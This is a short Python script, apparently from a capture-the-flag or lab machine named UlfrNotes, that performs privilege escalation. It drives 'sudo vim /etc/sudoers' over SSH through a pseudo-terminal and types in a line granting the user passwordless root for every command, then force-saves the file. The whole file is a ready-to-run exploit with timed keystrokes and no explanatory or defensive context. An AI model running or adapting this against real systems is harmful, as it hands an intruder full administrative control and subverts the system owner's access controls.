#!/usr/bin/env python3
# UlfrNotes privesc - drive `sudo /usr/bin/vim /etc/sudoers` through a pty.
# Keystrokes need 0.5-1s delays; vim marks sudoers [readonly], hence :wq!
import os, pty, time, sys

cmds = [b":append\r",
        b"tl ALL=(ALL:ALL) NOPASSWD: ALL\r",
        b".\r",
        b":wq!\r"]

pid, fd = pty.fork()
if pid == 0:
    os.execvp("ssh", ["ssh", "-tt", "TL@TARGET", "sudo /usr/bin/vim /etc/sudoers"])
for c in cmds:
    time.sleep(1)
    os.write(fd, c)
time.sleep(2)
os.write(fd, b"exit\r")
time.sleep(1)
os.waitpid(pid, 0)
